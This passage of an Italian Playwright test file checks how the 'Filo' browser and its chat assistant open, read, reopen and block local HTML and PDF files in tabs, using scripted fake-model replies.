  const data = { items: [{ mimeType: 'text/uri-list', data: url }, { mimeType: 'text/plain', data: url }], files: [], dragOperationsMask: 1 };
  for (const type of ['dragEnter', 'dragOver', 'drop']) await s.send('Input.dispatchDragEvent', { type, x, y, data });
  await s.detach().catch(() => {});
}
const centroDi = async (loc) => {
  const b = await loc.boundingBox();
  return { x: b.x + b.width / 2, y: b.y + b.height / 2 };
};

test('da un file aperto, un capitolo della stessa cartella trascinato sul «+» o su una scheda si apre come col Ctrl+clic; un file fuori lo dice', async ({ app, shell, avvisi }) => {
  test.setTimeout(60_000);
  const { dir, file, fuori } = preparaLibro();
  const { id } = await apriIndice(app, file);
  const homeId = await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
    .find((t) => String(t.url).startsWith('filo://newtab'))?.id);
  expect(homeId).toBeTruthy();

  const t0 = Date.now();
  await trascinaSullaFila(shell, pathToFileURL(join(dir, 'capitoli', 'cap1.html')).href, await centroDi(shell.locator('#tab-new')));
  let uno = null;
  await expect.poll(async () => (uno = await schedaFile(app, 'cap1.html')), { timeout: 10_000, message: 'sul «+» nasce la scheda del capitolo' }).toBeTruthy();
  expect(uno).not.toBe(id);
  let cap1 = null;
  await expect.poll(async () => Boolean(cap1 = await paginaDellaScheda(app, uno, (p) => p.url().startsWith('file:'))), { timeout: 10_000 }).toBe(true);
  await expect(cap1).toHaveTitle('Capitolo 1', { timeout: 10_000 });
  console.log(`capitolo sul «+» in ${Date.now() - t0} ms`);

  await attiva(app, id);
  await trascinaSullaFila(shell, pathToFileURL(join(dir, 'capitoli', 'cap2.html')).href, await centroDi(shell.locator(`.tab[data-id="${homeId}"]`)));
  await expect.poll(() => urlDellaScheda(app, homeId), { timeout: 10_000, message: 'al centro della home, la home mostra il capitolo' }).toMatch(/cap2\.html$/);
  let cap2 = null;
  await expect.poll(async () => Boolean(cap2 = await paginaDellaScheda(app, homeId, (p) => p.url().startsWith('file:'))), { timeout: 10_000 }).toBe(true);
  await expect(cap2).toHaveTitle('Capitolo 2', { timeout: 10_000 });
  expect(await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activeId)).toBe(homeId);

  await attiva(app, id);
  const n = await schedeFile(app);
  await trascinaSullaFila(shell, pathToFileURL(fuori).href, await centroDi(shell.locator('#tab-new')));
  await expect((await avvisi()).locator('.shell-notif.show', { hasText: /File del computer bloccato per sicurezza: .*fuori\.html/ })).toBeVisible({ timeout: 8000 });
  expect(await schedeFile(app)).toBe(n);
  expect(await schedaFile(app, 'fuori.html')).toBeNull();

  // Al centro della scheda da cui parte, il capitolo si apre lì, come col clic.
  await attiva(app, id);
  await trascinaSullaFila(shell, pathToFileURL(join(dir, 'capitoli', 'cap1.html')).href, await centroDi(shell.locator(`.tab[data-id="${id}"]`)));
  await expect.poll(() => urlDellaScheda(app, id), { timeout: 10_000, message: 'l\'indice mostra il capitolo' }).toMatch(/cap1\.html$/);
  expect(await schedeFile(app)).toBe(n);
});

test('un percorso fra virgolette, come lo copia «Copia come percorso», si apre come senza e non diventa una ricerca', async ({ app }) => {
  const { file } = preparaReport();
  await home(app);
  for (const scritto of [`"${file}"`, `'${file}'`, `“${file}”`]) {
    const r = await execAction(app, { type: 'NAVIGA', url: scritto }, { parole: `aprimi ${scritto}` });
    expect(r.executed, `${scritto}: ${JSON.stringify(r)}`).toBe(true);
    expect(r.needsConfirm, scritto).toBeFalsy();
  }
  await expect.poll(() => schedeFile(app), { timeout: 10_000 }).toBe(3);
  const cercate = await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
    .map((t) => String(t.url || '')).filter((u) => /google\.|search/i.test(u)));
  expect(cercate, 'il percorso non finisce in una ricerca').toEqual([]);
});

test('un nome quasi giusto apre l\'unico file che gli somiglia e il modello lo dice; due simili non aprono niente', async ({ app }) => {
  test.setTimeout(60_000);
  const dir = join(cartellaTemporanea('quasi-'), 'Documenti');
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'Singolarità — appunti.html'), '<!doctype html><meta charset="utf-8"><title>Appunti</title><p>a</p>');
  writeFileSync(join(dir, 'Città – mappa.html'), '<!doctype html><title>Mappa 1</title>');
  writeFileSync(join(dir, 'Città — mappa.html'), '<!doctype html><title>Mappa 2</title>');
  const scritto = join(dir, 'Singolarita - appunti.html');
  const page = await home(app);
  await modelloFinto(app, [
    { toolCalls: [{ id: 'q1', name: 'NAVIGA', arguments: JSON.stringify({ url: scritto }) }] },
    { text: 'Aperto.' },
  ]);
  await chiedi(page, `aprimi ${scritto}`);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, encodeURIComponent('Singolarità — appunti.html'))), { timeout: 15_000, message: 'il file dal nome quasi uguale si apre' }).toBeTruthy();
  await expect.poll(async () => (await chiamateAlModello(app)).length, { timeout: 10_000 }).toBeGreaterThanOrEqual(2);
  expect(JSON.stringify((await chiamateAlModello(app))[1]), 'il modello sa che ha aperto un altro nome').toContain('questo è l\'unico file col nome quasi uguale');
  expect(await page.getByText('Potrebbe inviare tuoi dati').count()).toBe(0);
  await ripristina(app);

  const due = join(dir, 'Citta - mappa.html');
  const r = await execAction(app, { type: 'NAVIGA', url: due }, { parole: `apri ${due}` });
  expect(r.executed).toBeFalsy();
  expect(r.output).toMatchObject({ blocked: 'file', motivo: 'assente' });
  expect([...r.output.ambigui].sort()).toEqual(['Città – mappa.html', 'Città — mappa.html']);
  expect(await schedaFile(app, 'mappa.html')).toBeNull();

  // Dalla chat: il modello riceve i due nomi e l'indicazione di chiedere quale (#1905.15).
  await modelloFinto(app, [
    { toolCalls: [{ id: 'q2', name: 'NAVIGA', arguments: JSON.stringify({ url: due }) }] },
    { text: 'Quale dei due?' },
  ]);
  await chiedi(page, `aprimi ${due}`);
  await expect.poll(async () => (await chiamateAlModello(app)).length, { timeout: 15_000 }).toBeGreaterThanOrEqual(2);
  const visto = JSON.stringify((await chiamateAlModello(app))[1]);
  expect(visto, 'i due nomi fra cui scegliere').toContain('Città – mappa.html');
  expect(visto).toContain('Città — mappa.html');
  expect(visto, 'chiede all\'utente invece di indovinare').toContain('Chiedi all\'utente quale aprire');
  expect(await schedaFile(app, 'mappa.html')).toBeNull();
  await ripristina(app);
});

test('quando un file non si apre, al modello arriva il perché da dire all\'utente', async ({ app }) => {
  test.setTimeout(60_000);
  const { dir, file } = preparaReport();
  const page = await home(app);
  const percorsi = [join(dir, 'manca.html'), dir, join(dir, 'conti.pptx')];
  await modelloFinto(app, [
    { toolCalls: percorsi.map((p, i) => ({ id: `f${i}`, name: 'NAVIGA', arguments: JSON.stringify({ url: p }) })) },
    { text: 'Non si aprono.' },
  ]);
  await chiedi(page, `aprimi ${percorsi.join(' e ')}`);
  await expect.poll(async () => (await chiamateAlModello(app)).length, { timeout: 15_000 }).toBeGreaterThanOrEqual(2);
  const visto = JSON.stringify((await chiamateAlModello(app))[1]);
  expect(visto).toContain('il file non esiste a quel percorso');
  expect(visto).toContain('è una cartella, non un file');
  expect(visto).toContain('una scheda mostra solo pagine HTML, PDF');
  expect(await schedeFile(app)).toBe(0);
  await ripristina(app);

  // L'Aiuto sopra un sito: l'esito vero, nel testo che il turno della chat gli manda.
  const action = { type: 'NAVIGA', url: file };
  const res = await execAction(app, action, { assistente: true, parole: `apri ${file}` });
  const testo = await app.evaluate((_e, x) => {
    const rq = process.mainModule.require;
    return rq(rq('node:path').join(process.cwd(), 'src/main/services/osservazioniPerModello.js')).toolResultText(x);
  }, { action, res, rendered: { ...action, _output: res.output } });
  expect(testo).toContain('l\'utente può chiederlo dalla chat della home');
});

test('chiusa, la scheda del file torna col clic sulla sua pagina nel filo della home', async ({ app }) => {
  test.setTimeout(60_000);
  const { file } = preparaReport();
  const page = await home(app);
  await apriEChiudi(app, file);
  await app.evaluate(({ BrowserWindow }) => {
    const tm = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs;
    tm.activate(tm.tabs.find((t) => String(t.url).startsWith('filo://newtab')).id);
  });
  const riga = page.locator('.dash-pagine', { hasText: 'Report locale' }).last();
  await expect(riga).toBeVisible({ timeout: 10_000 });
  await riga.locator('.dash-pagine-testa').click();
  await riga.locator('.dash-pagina', { hasText: 'Report locale' }).first().click();
  await siVede(app, '2026-10-30-riquadro.html');
});

// #1905.3 — col report locale davanti, «riassumi questa pagina» legge la scheda com'è, testo scritto dagli script
// compreso; e «questa pagina» è lui, non l'ultimo sito guardato.
test('aperto un report locale che scrive i numeri con uno script, Filo lo legge dalla scheda come la vede l\'utente', async ({ app, testServer }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const file = join(dir, 'vendite.html');
  writeFileSync(file, `<!doctype html><meta charset="utf-8"><title>Vendite</title><h1>Vendite di novembre</h1><p id="n">calcolo…</p>
<script>document.getElementById('n').textContent = 'Fatturato totale ' + (4000 + 217) + ' euro';</script>`);
  const page = await home(app);
  // Un sito guardato prima: la chat non deve ripiegare su di lui.
  const sito = await app.evaluate(({ BrowserWindow }, u) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.openTab(u, { activate: true }), testServer.html('<title>Sito di prima</title><p>sito</p>'));
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'vendite.html')), { timeout: 10_000 }).toBeTruthy();
  await expect.poll(() => titoloDellaScheda(app, id), { timeout: 10_000 }).toBe('Vendite');
  await app.evaluate(({ BrowserWindow }) => {
    const tm = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs;
    tm.activate(tm.tabs.find((t) => String(t.url).startsWith('filo://newtab')).id);
  });

  await modelloFinto(app, [
    { toolCalls: [{ id: 'l1', name: 'LEGGI_PAGINA', arguments: JSON.stringify({ url: pathToFileURL(file).href }) }] },
    { text: 'Il fatturato è di 4217 euro.' },
  ]);
  await chiedi(page, 'riassumimi la pagina che ho aperto');
  await expect.poll(async () => JSON.stringify(await chiamateAlModello(app)), { timeout: 15_000, message: 'il modello riceve il testo che lo script ha scritto' }).toContain('Fatturato totale 4217 euro');
  await ripristina(app);

  // Per numero, come la vede il modello in TAB APERTE.
  const numero = await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.findIndex((t) => t.id === i) + 1, id);
  const perNumero = await execAction(app, { type: 'LEGGI_PAGINA', scheda: numero }, { parole: 'cosa dice la pagina che ho aperto?' });
  expect(perNumero.output).toMatchObject({ ok: true, fonte: 'scheda', titolo: 'Vendite' });
  expect(perNumero.output.testo).toContain('Fatturato totale 4217 euro');

  // «Salvala per dopo» col report davanti non salva e chiude il sito guardato prima.
  const salva = await execAction(app, { type: 'SALVA_PER_DOPO' }, { parole: 'salvala per dopo' });
  expect(salva.executed).toBeFalsy();
  expect(salva.output.error).toMatch(/file del computer/);
  expect(await app.evaluate(({ BrowserWindow }, s) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.some((t) => t.id === s), sito), 'il sito resta aperto').toBe(true);
  // Alt+S segue la stessa regola (#2371.1): la lista non riaprirebbe un file, quindi avvisa e la scheda resta.
  await app.evaluate(({ BrowserWindow }, i) => {
    const w = BrowserWindow.getAllWindows().find((x) => x._filoTabs);
    w._filoTabs.activate(i);
    globalThis.__avvisi = [];
    const vera = w.webContents.send.bind(w.webContents);
    w.webContents.send = (canale, dati, ...r) => { if (canale === 'shell:toast') globalThis.__avvisi.push(dati.text); return vera(canale, dati, ...r); };
    globalThis.__filoShortcuts.dispatch('save-for-later', w);
  }, id);
  await expect.poll(() => app.evaluate(() => globalThis.__avvisi), { timeout: 8_000 }).toContain('Per dopo si salvano solo le pagine web: questa resta aperta');
  expect(await app.evaluate(async () => (await globalThis.SN_SAVED_PAGES.list()).length)).toBe(0);
  expect(await schedeFile(app), 'la scheda del file resta aperta').toBe(1);
  const barra = await barraPage(app);
  await comandaBarra(app, 'clic');
  await pannelloFermo(barra);
  await expect(barra.locator('#nav .ico[data-id="saveForLater"]')).toHaveAttribute('data-sugg', 'Per dopo si salvano solo le pagine web', { timeout: 8_000 });

  // Un file che non è aperto in una scheda non si legge così: niente disco, niente rete.
  const nonAperto = await execAction(app, { type: 'LEGGI_PAGINA', url: pathToFileURL(join(dir, 'pagina2.html')).href }, { parole: 'leggi' });
  expect(nonAperto.output).toMatchObject({ ok: false, errore: 'file' });
});

// #1905.3 — un file che non c'è non lascia la scheda bianca: la pagina d'errore lo dice, la scheda resta sul file, e
// rimesso il file «Riprova» o la ricarica lo riaprono.
const urlDellaScheda = (app, id) => app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.find((x) => x.id === i)?.url, id);
const titoloDellaScheda = (app, id) => app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.find((x) => x.id === i)?.title, id);
async function fileNonTrovato(app, id, nome) {
  let pagina = null;
  await expect.poll(async () => Boolean(pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('filo://error'))), { timeout: 10_000, message: 'la scheda mostra la pagina d\'errore' }).toBe(true);
  await expect(pagina.locator('#err-title')).toHaveText('File non trovato');
  await expect(pagina.locator('#err-host')).toContainText(nome);
  await expect(pagina.locator('#err-retry')).toBeVisible();
  await expect.poll(() => urlDellaScheda(app, id), { message: 'per l\'utente la scheda resta sul file' }).toMatch(new RegExp(`^file:.*${nome.replace('.', '\\.')}$`));
  await expect.poll(() => titoloDellaScheda(app, id), { message: 'la linguetta dice il nome del file' }).toBe(nome);
  return pagina;
}

test('un collegamento a un capitolo che non c\'è mostra «File non trovato», e rimesso il file «Riprova» lo apre', async ({ app }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const indice = join(dir, 'indice.html');
  writeFileSync(indice, '<!doctype html><meta charset="utf-8"><title>Indice</title><a id="c3" href="capitolo3.html">Capitolo tre</a>');
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: indice }, { parole: `aprimi ${indice}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'indice.html')), { timeout: 10_000 }).toBeTruthy();
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activate(i), id);
  const pagina = await paginaDellaScheda(app, id, (p) => p.url().startsWith('file:'));
  await expect(pagina).toHaveTitle('Indice');
  await pagina.locator('#c3').click();
  const errore = await fileNonTrovato(app, id, 'capitolo3.html');
  mkdirSync(SHOTS, { recursive: true });
  await errore.screenshot({ path: join(SHOTS, 'file-del-computer-non-trovato.png') });

  writeFileSync(join(dir, 'capitolo3.html'), '<!doctype html><meta charset="utf-8"><title>Capitolo tre</title><p>tre</p>');
  await errore.locator('#err-retry').click();
  await expect.poll(async () => { const p = await paginaDellaScheda(app, id, (x) => x.url().startsWith('file:')); return p ? p.title() : ''; }, { timeout: 10_000 }).toBe('Capitolo tre');
});

test('un file cancellato e poi ricaricato mostra «File non trovato», e rimesso al suo posto la ricarica lo riapre', async ({ app }) => {
  test.setTimeout(60_000);
  const { file } = preparaReport();
  const testo = (await import('node:fs')).readFileSync(file, 'utf8');
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, '2026-10-30-riquadro.html')), { timeout: 10_000 }).toBeTruthy();
  await expect.poll(() => titoloDellaScheda(app, id), { timeout: 10_000 }).toBe('Report locale');
  rmSync(file);
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.reload(i), id);
  await fileNonTrovato(app, id, '2026-10-30-riquadro.html');

  writeFileSync(file, testo);
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.reload(i), id);
  await expect.poll(() => titoloDellaScheda(app, id), { timeout: 10_000, message: 'la ricarica riapre il file' }).toBe('Report locale');
});

test('riaperto Filo, la scheda di un file spostato dice «File non trovato» col suo nome, e resta sul file', async ({ app }) => {
  test.setTimeout(60_000);
  const { file, dir } = preparaReport();
  await home(app);
  const spostato = join(dir, '..', 'spostato.html');
  copyFileSync(file, spostato);
  rmSync(file);
  await app.evaluate(async ({ BrowserWindow }, u) => {
    const tm = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs;
    await globalThis.SN_STORAGE.setRaw(tm._sessionKey(), { tabs: ['filo://newtab/', u], activeIndex: 1 });
    await tm.restoreSession();
  }, pathToFileURL(file).href);
  let id = null;
  await expect.poll(async () => (id = await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
    .find((t) => /2026-10-30-riquadro\.html$/.test(t.url || ''))?.id || null)), { timeout: 10_000 }).toBeTruthy();
  await fileNonTrovato(app, id, '2026-10-30-riquadro.html');
  // La sessione salvata tiene il file, non la pagina d'errore: rimesso al suo posto, torna al prossimo avvio.
  await expect.poll(() => app.evaluate(({ BrowserWindow }) => {
    const tm = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs;
    return tm.tabs.map((t) => t.url).filter((u) => /^filo:\/\/error/.test(u)).length;
  })).toBe(0);
});

// #1905.3 — un PDF aperto in una scheda si legge come il report accanto: il visore non dà testo, il suo file sì.
test('aperto un PDF del computer, «riassumimi il PDF che ho aperto» riceve il suo testo, non una scheda vuota', async ({ app }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const pdf = join(dir, 'estratto conto.pdf');
  copyFileSync(join(process.cwd(), 'tests', 'fixtures', 'documenti', 'documento-con-testo.pdf'), pdf);
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: pdf }, { parole: `aprimi ${pdf}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'estratto%20conto.pdf')), { timeout: 10_000 }).toBeTruthy();
  const numero = await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.findIndex((t) => t.id === i) + 1, id);
  let letto = null;
  await expect.poll(async () => {
    letto = await execAction(app, { type: 'LEGGI_PAGINA', scheda: numero }, { parole: 'riassumimi il PDF che ho aperto' });
    return letto.output.testo || '';
  }, { timeout: 10_000, message: 'il modello riceve il testo del PDF' }).toContain('Giacenza media: 1.234,56 euro');
  expect(letto.output).toMatchObject({ ok: true, fonte: 'scheda', tipo: 'pdf' });
});

// #2885.1 — il PDF di una scheda si legge dal suo file con la lettura dei documenti: si fermava ai primi 16.000 caratteri.
test('un PDF lungo aperto in una scheda si legge fino all\'ultima pagina, non solo i primi 16.000 caratteri', async ({ app }) => {
  test.setTimeout(60_000);
  const { dir } = preparaReport();
  const file = join(dir, 'bilancio lungo.pdf');
  const pagine = Array.from({ length: 16 }, (_, k) => Array.from({ length: 50 }, (_, i) => `Voce ${k}.${i} del bilancio con importo, data e causale.`));
  pagine[15].push('TOTALE ATTIVO: 98.765 euro');
  writeFileSync(file, pdf(pagine));
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'bilancio%20lungo.pdf')), { timeout: 10_000 }).toBeTruthy();
  const numero = await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs.findIndex((t) => t.id === i) + 1, id);
  let primo = null;
  await expect.poll(async () => {
    primo = await execAction(app, { type: 'LEGGI_PAGINA', scheda: numero }, { parole: 'quanto fa il totale attivo nel PDF che ho aperto?' });
    return primo.output.totale || 0;
  }, { timeout: 10_000, message: 'il modello riceve tutto il testo del PDF' }).toBeGreaterThan(40000);
  expect(primo.output).toMatchObject({ ok: true, fonte: 'scheda', tipo: 'pdf', scaricataInParte: false });
  const fondo = await execAction(app, { type: 'LEGGI_PAGINA', scheda: numero, da: primo.output.totale - 2000 }, { parole: 'leggi il seguito' });
  expect(fondo.output.testo).toContain('TOTALE ATTIVO: 98.765 euro');
});

// #1905.3 — il percorso com'era incollato porta alla scheda aperta, senza l'OK dei dati verso un sito.
test('aperto un report col percorso incollato, la lettura con lo stesso percorso legge la scheda senza chiedere niente', async ({ app }) => {
  const { dir } = preparaReport();
  const file = join(dir, 'vendite.html');
  writeFileSync(file, '<!doctype html><meta charset="utf-8"><title>Vendite</title><p id="n">x</p><script>document.getElementById("n").textContent = "Totale " + (4000 + 217);</script>');
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'vendite.html')), { timeout: 10_000 }).toBeTruthy();
  await expect.poll(() => titoloDellaScheda(app, id), { timeout: 10_000 }).toBe('Vendite');
  const r = await execAction(app, { type: 'LEGGI_PAGINA', url: file }, { parole: `aprimi ${file} e dimmi cosa dice` });
  expect(r.needsConfirm, 'nessun OK sui dati verso un sito').toBeFalsy();
  expect(r.output).toMatchObject({ ok: true, fonte: 'scheda' });
  expect(r.output.testo).toContain('Totale 4217');
});

// #1905.3 — col file davanti «fammi uscire da un altro paese» non cade sull'ultimo sito guardato.
test('col report locale davanti, «apri da un altro paese» non tocca il sito guardato prima', async ({ app, testServer }) => {
  const { file } = preparaReport();
  await app.evaluate(async () => globalThis.SN_STORAGE.updateSettings({ proxy: { datacenter: 'socks5://127.0.0.1:9', bypass: '<-loopback>' } }));
  await home(app);
  const sito = await app.evaluate(({ BrowserWindow }, u) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.openTab(u, { activate: true }), testServer.html('<title>Sito di prima</title><p>sito</p>'));
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `aprimi ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, '2026-10-30-riquadro.html')), { timeout: 10_000 }).toBeTruthy();
  await app.evaluate(({ BrowserWindow }, i) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.activate(i), id);
  const r = await execAction(app, { type: 'PROXY_TAB', country: 'fr' }, { parole: 'aprila dalla Francia' });
  expect(r.executed).toBeFalsy();
  expect(r.output).toMatchObject({ proxy: 'no_web_tab' });
  const conProxy = await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs.tabs
    .filter((t) => t.proxyCountry || t.proxy).map((t) => t.id));
  expect(conProxy, 'né il file né il sito di prima escono da un altro paese').not.toContain(sito);
  expect(conProxy).not.toContain(id);
});

const tm = (app, fn, arg) => app.evaluate(({ BrowserWindow }, { fn, arg }) => {
  const t = BrowserWindow.getAllWindows().find((w) => w._filoTabs)._filoTabs;
  return new Function('tm', 'arg', `return (${fn})(tm, arg);`)(t, arg);
}, { fn: fn.toString(), arg });
const chiudi = (app, id) => tm(app, (t, i) => t.closeTab(i), id);
const riapri = (app) => tm(app, (t) => t.riapriChiusa({ tasto: 'ctrl_shift_t' }));
async function paginaFile(app, id, fine) {
  let p = null;
  await expect.poll(async () => Boolean(p = await paginaDellaScheda(app, id, (x) => x.url().endsWith(fine))), { timeout: 10_000, message: `la pagina ${fine}` }).toBe(true);
  return p;
}
const fotoSiVede = (p) => expect.poll(() => p.evaluate(() => document.getElementById('i').naturalWidth), { timeout: 10_000, message: 'la foto della cartella dell\'indice si vede' }).toBeGreaterThan(0);

// #1905.11 — la scheda riaperta di un file tiene la cronologia e la cartella da cui leggeva (pila, archivio, sessione).
test('riaperto con Ctrl+Shift+T, il capitolo seguito dall\'indice torna all\'indice con Indietro e vede ancora la foto dell\'indice', async ({ app }) => {
  test.setTimeout(90_000);
  const { file } = preparaIndice();
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'indice.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  const indice = await paginaFile(app, id, 'indice.html');
  await expect(indice).toHaveTitle('Indice', { timeout: 10_000 });

  // Nella stessa scheda, poi chiusa e riaperta.
  await indice.locator('#ctrl').click();
  await expect.poll(() => schedaFile(app, 'cap2.html'), { timeout: 10_000 }).toBe(id);
  await chiudi(app, id);
  await expect.poll(() => schedeFile(app)).toBe(0);
  await riapri(app);
  let r = null;
  await expect.poll(async () => (r = await schedaFile(app, 'cap2.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, r);
  await fotoSiVede(await paginaFile(app, r, 'cap2.html'));
  expect(await tm(app, (t, i) => t.puoTornare(t.tabs.find((x) => x.id === i), 'indietro'), r), 'Indietro ha dove andare').toBe(true);
  await tm(app, (t, i) => t.goBack(i), r);
  await expect.poll(() => schedaFile(app, 'indice.html'), { timeout: 10_000, message: 'Indietro riporta all\'indice' }).toBe(r);
  await expect(await paginaFile(app, r, 'indice.html')).toHaveTitle('Indice', { timeout: 10_000 });

  // In una scheda nuova dall'indice, chiusa e riaperta: dalla pila, e dall'archivio come dopo un riavvio.
  const ind = await paginaFile(app, r, 'indice.html');
  await ind.locator('#nuova').click();
  let c = null;
  await expect.poll(async () => (c = await schedaFile(app, 'cap1.html')), { timeout: 10_000 }).toBeTruthy();
  await fotoSiVede(await paginaFile(app, c, 'cap1.html'));
  await chiudi(app, c);
  await expect.poll(() => schedaFile(app, 'cap1.html')).toBeNull();
  await riapri(app);
  await expect.poll(async () => (c = await schedaFile(app, 'cap1.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, c);
  await fotoSiVede(await paginaFile(app, c, 'cap1.html'));
  await chiudi(app, c);
  let arch = null;
  await expect.poll(async () => (arch = await idInArchivio(app, 'cap1.html')), { timeout: 10_000 }).toBeTruthy();
  await expect.poll(() => app.evaluate(async (_e, a) => ((await globalThis.SN_ARCHIVED_TABS.list()).find((x) => x.id === a) || {}).fileBase, arch))
    .toMatch(/libro\/indice\.html$/);
  await tm(app, (t, a) => t._pilaChiuse().dimentica([a]), arch);
  await riapri(app);
  await expect.poll(async () => (c = await schedaFile(app, 'cap1.html')), { timeout: 10_000, message: 'dall\'archivio' }).toBeTruthy();
  await attiva(app, c);
  await fotoSiVede(await paginaFile(app, c, 'cap1.html'));

  // Dalla sessione salvata, riaperto Filo.
  const stato = await tm(app, (t) => t.sessionState());
  expect(stato.basi && stato.basi.some((b) => /libro\/indice\.html$/.test(b || '')), 'la sessione ricorda la cartella dell\'indice').toBe(true);
  for (const t of await tm(app, (x) => x.tabs.filter((y) => /^file:/.test(y.url || '')).map((y) => y.id))) await chiudi(app, t);
  await tm(app, async (t, s) => { await globalThis.SN_STORAGE.setRaw(t._sessionKey(), s); await t.restoreSession(); }, stato);
  await expect.poll(async () => (c = await schedaFile(app, 'cap1.html')), { timeout: 10_000, message: 'dalla sessione' }).toBeTruthy();
  await attiva(app, c);
  await fotoSiVede(await paginaFile(app, c, 'cap1.html'));
});

// #1905.12 — un collegamento a un sito da una pagina del computer: col clic si apre il sito, in una scheda normale.
test('in una pagina del computer il clic su un collegamento a un sito apre il sito in una scheda normale; senza clic niente', async ({ app, testServer }) => {
  test.setTimeout(60_000);
  const sito = testServer.html('<!doctype html><title>Il sito vero</title><p>sito</p>');
  const altro = testServer.html('<!doctype html><title>Da solo</title><p>no</p>');
  const dir = join(cartellaTemporanea('collegamenti-'), 'salvata');
  mkdirSync(dir, { recursive: true });
  const file = join(dir, 'collegamenti.html');
  writeFileSync(file, `<!doctype html><meta charset="utf-8"><title>Pagina salvata</title>
    <p><a id="sito" href="${sito}">vai al sito</a></p><p><a id="nuova" href="${sito}?n=2" target="_blank">in una nuova</a></p>`);
  await home(app);
  expect((await execAction(app, { type: 'NAVIGA', url: file }, { parole: `apri ${file}` })).executed).toBe(true);
  let id = null;
  await expect.poll(async () => (id = await schedaFile(app, 'collegamenti.html')), { timeout: 10_000 }).toBeTruthy();
  await attiva(app, id);
  const pagina = await paginaFile(app, id, 'collegamenti.html');
  await expect(pagina).toHaveTitle('Pagina salvata', { timeout: 10_000 });
  const schedeSul = (u) => tm(app, (t, u) => t.tabs.filter((x) => String(x.url || '') === u).map((x) => ({ id: x.id, file: x.partition })), u);

  // Prima il target=_blank, che non tocca la pagina; il salto fermato dopo lascia Playwright in attesa di una
  // navigazione, quindi quel clic passa dal mouse, che non aspetta.
  await pagina.locator('#nuova').click();
  await expect.poll(async () => (await schedeSul(`${sito}?n=2`)).length, { timeout: 10_000, message: 'target=_blank apre il sito' }).toBe(1);
  await attiva(app, id);
  const box = await pagina.locator('#sito').boundingBox();
  await new Promise((ok) => setTimeout(ok, 1500));
  const t0 = Date.now();
  await pagina.mouse.click(box.x + box.width / 2, box.y + box.height / 2);
  let aperte = [];
  await expect.poll(async () => (aperte = await schedeSul(sito)).length, { timeout: 10_000, message: 'il clic apre il sito' }).toBe(1);
  console.log(`collegamento al sito aperto in ${Date.now() - t0} ms`);
  expect(aperte[0].id, 'in una scheda nuova: il file resta').not.toBe(id);
  expect(String(aperte[0].file || ''), 'fuori dalla sessione del file').not.toMatch(/file-del-computer/);
  const vista = await paginaDellaScheda(app, aperte[0].id, (p) => p.url().startsWith(sito));
  await expect.poll(async () => (vista || await paginaDellaScheda(app, aperte[0].id, (p) => p.url().startsWith(sito))) !== null).toBe(true);
